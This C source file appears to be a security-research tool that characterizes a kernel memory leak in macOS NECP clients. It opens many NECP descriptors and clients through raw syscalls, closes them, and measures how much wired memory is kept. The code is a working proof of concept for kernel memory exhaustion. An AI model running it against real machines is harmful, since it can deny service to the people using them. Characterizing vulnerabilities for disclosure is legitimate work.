/*
 * necp_leak_test.c — NECP Kernel Memory Leak Characterization
 *
 * Tests whether NECP client cleanup properly reclaims kernel memory.
 * The combined exhaustion finding showed 1.7-4 GB wired memory retained
 * after closing all NECP fds. This tool isolates and measures the leak.
 *
 * Strategy:
 * 1. Measure baseline wired memory
 * 2. Create N NECP fds with M clients each
 * 3. Measure wired memory at peak
 * 4. Close all fds (cleanup)
 * 5. Wait for kernel GC
 * 6. Measure wired memory post-cleanup
 * 7. Repeat cycles to test accumulation
 *
 * Authorized security research — MacBook Air M5 (T8142)
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <time.h>
#include <mach/mach.h>
#include <mach/host_info.h>

#pragma clang diagnostic ignored "-Wdeprecated-declarations"

typedef struct {
    uint64_t wired_bytes;
    uint64_t free_bytes;
    uint64_t active_bytes;
    uint64_t inactive_bytes;
    uint64_t compressed_bytes;
    uint64_t compressor_bytes;
} mem_snapshot_t;

static mem_snapshot_t get_mem(void) {
    mem_snapshot_t m = {0};
    vm_statistics64_data_t s;
    mach_msg_type_number_t cnt = HOST_VM_INFO64_COUNT;
    vm_size_t pgsz;
    host_page_size(mach_host_self(), &pgsz);

    if (host_statistics64(mach_host_self(), HOST_VM_INFO64,
        (host_info64_t)&s, &cnt) == KERN_SUCCESS) {
        m.wired_bytes = (uint64_t)s.wire_count * pgsz;
        m.free_bytes = (uint64_t)s.free_count * pgsz;
        m.active_bytes = (uint64_t)s.active_count * pgsz;
        m.inactive_bytes = (uint64_t)s.inactive_count * pgsz;
        m.compressed_bytes = (uint64_t)s.total_uncompressed_pages_in_compressor * pgsz;
        m.compressor_bytes = (uint64_t)s.compressor_page_count * pgsz;
    }
    return m;
}

static void print_mem(const char *label, mem_snapshot_t *m) {
    printf("  %-20s wired=%5.0f MB  free=%5.0f MB  active=%5.0f MB  compressed=%5.0f MB\n",
        label,
        m->wired_bytes / (1024.0 * 1024.0),
        m->free_bytes / (1024.0 * 1024.0),
        m->active_bytes / (1024.0 * 1024.0),
        m->compressed_bytes / (1024.0 * 1024.0));
}

static double mb_diff(uint64_t a, uint64_t b) {
    if (a > b) return (double)(a - b) / (1024.0 * 1024.0);
    return -(double)(b - a) / (1024.0 * 1024.0);
}

int main(int argc, char **argv) {
    int fds_per_cycle = 100;
    int clients_per_fd = 100;
    int cycles = 5;
    int gc_wait_sec = 3;

    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--fds") == 0 && i+1 < argc)
            fds_per_cycle = atoi(argv[++i]);
        else if (strcmp(argv[i], "--clients") == 0 && i+1 < argc)
            clients_per_fd = atoi(argv[++i]);
        else if (strcmp(argv[i], "--cycles") == 0 && i+1 < argc)
            cycles = atoi(argv[++i]);
        else if (strcmp(argv[i], "--gc-wait") == 0 && i+1 < argc)
            gc_wait_sec = atoi(argv[++i]);
        else if (strcmp(argv[i], "-h") == 0) {
            printf("Usage: %s [--fds N] [--clients N] [--cycles N] [--gc-wait SEC]\n", argv[0]);
            return 0;
        }
    }

    int total_per_cycle = fds_per_cycle * clients_per_fd;
    printf("=== NECP Kernel Memory Leak Test ===\n");
    printf("MacBook Air M5 (T8142), macOS 26.3.1\n");
    printf("PID: %d\n", getpid());
    printf("Plan: %d cycles × %d fds × %d clients = %d objects/cycle\n",
        cycles, fds_per_cycle, clients_per_fd, total_per_cycle);
    printf("GC wait: %d seconds between cycles\n\n", gc_wait_sec);

    mem_snapshot_t baseline = get_mem();
    print_mem("BASELINE:", &baseline);
    printf("\n");

    double cumulative_leak = 0;

    for (int c = 0; c < cycles; c++) {
        printf("--- Cycle %d/%d ---\n", c + 1, cycles);

        mem_snapshot_t pre = get_mem();
        print_mem("Pre-alloc:", &pre);

        /* Allocate */
        int *fd_list = calloc(fds_per_cycle, sizeof(int));
        int total_clients = 0;
        struct timespec t1, t2;
        clock_gettime(CLOCK_MONOTONIC, &t1);

        for (int i = 0; i < fds_per_cycle; i++) {
            fd_list[i] = syscall(501, 0, 0); /* necp_open */
            if (fd_list[i] < 0) {
                printf("  necp_open failed at %d: %s\n", i, strerror(errno));
                fds_per_cycle = i;
                break;
            }
            for (int j = 0; j < clients_per_fd; j++) {
                uint8_t tlv[8] = {0x01, 0x04, 0, 0, 0, 0, 0, 0};
                uint8_t id[16] = {0};
                int rc = syscall(502, fd_list[i], 1, id, sizeof(id),
                    tlv, sizeof(tlv));
                if (rc < 0) break;
                total_clients++;
            }
        }

        clock_gettime(CLOCK_MONOTONIC, &t2);
        double alloc_ms = (t2.tv_sec - t1.tv_sec) * 1000.0 +
            (t2.tv_nsec - t1.tv_nsec) / 1e6;

        mem_snapshot_t peak = get_mem();
        print_mem("Peak:", &peak);
        printf("  Allocated: %d fds, %d clients in %.0f ms\n",
            fds_per_cycle, total_clients, alloc_ms);
        printf("  Wired delta: %+.1f MB\n", mb_diff(peak.wired_bytes, pre.wired_bytes));

        /* Cleanup — close all fds */
        clock_gettime(CLOCK_MONOTONIC, &t1);
        for (int i = 0; i < fds_per_cycle; i++) {
            if (fd_list[i] >= 0)
                close(fd_list[i]);
        }
        clock_gettime(CLOCK_MONOTONIC, &t2);
        double cleanup_ms = (t2.tv_sec - t1.tv_sec) * 1000.0 +
            (t2.tv_nsec - t1.tv_nsec) / 1e6;
        free(fd_list);

        /* Immediate post-cleanup */
        mem_snapshot_t post_imm = get_mem();
        print_mem("Post-cleanup:", &post_imm);
        printf("  Cleanup time: %.0f ms\n", cleanup_ms);
        printf("  Wired released: %.1f MB (of %.1f MB peak)\n",
            mb_diff(peak.wired_bytes, post_imm.wired_bytes),
            mb_diff(peak.wired_bytes, pre.wired_bytes));

        /* Wait for kernel GC */
        printf("  Waiting %d sec for kernel GC...\n", gc_wait_sec);
        sleep(gc_wait_sec);

        mem_snapshot_t post_gc = get_mem();
        print_mem("Post-GC:", &post_gc);

        double leak = mb_diff(post_gc.wired_bytes, pre.wired_bytes);
        cumulative_leak += leak;
        printf("  ** Cycle leak: %+.1f MB wired (vs pre-alloc)\n", leak);
        printf("  ** Cumulative from baseline: %+.1f MB\n",
            mb_diff(post_gc.wired_bytes, baseline.wired_bytes));
        printf("\n");
    }

    printf("=== Summary ===\n");
    mem_snapshot_t final_m = get_mem();
    print_mem("Final:", &final_m);
    printf("Total wired delta from baseline: %+.1f MB\n",
        mb_diff(final_m.wired_bytes, baseline.wired_bytes));
    printf("Average leak per cycle: %+.1f MB (%d objects/cycle)\n",
        cumulative_leak / cycles, total_per_cycle);

    double bytes_per_object = 0;
    if (total_per_cycle > 0) {
        double total_leaked = mb_diff(final_m.wired_bytes, baseline.wired_bytes);
        bytes_per_object = (total_leaked * 1024 * 1024) / (cycles * total_per_cycle);
    }
    printf("Estimated leak per object: %.0f bytes\n", bytes_per_object);

    if (mb_diff(final_m.wired_bytes, baseline.wired_bytes) > 10.0)
        printf("\n!!! KERNEL MEMORY LEAK CONFIRMED — %.1f MB retained after full cleanup !!!\n",
            mb_diff(final_m.wired_bytes, baseline.wired_bytes));
    else
        printf("\nMemory properly reclaimed (delta < 10 MB)\n");

    return 0;
}
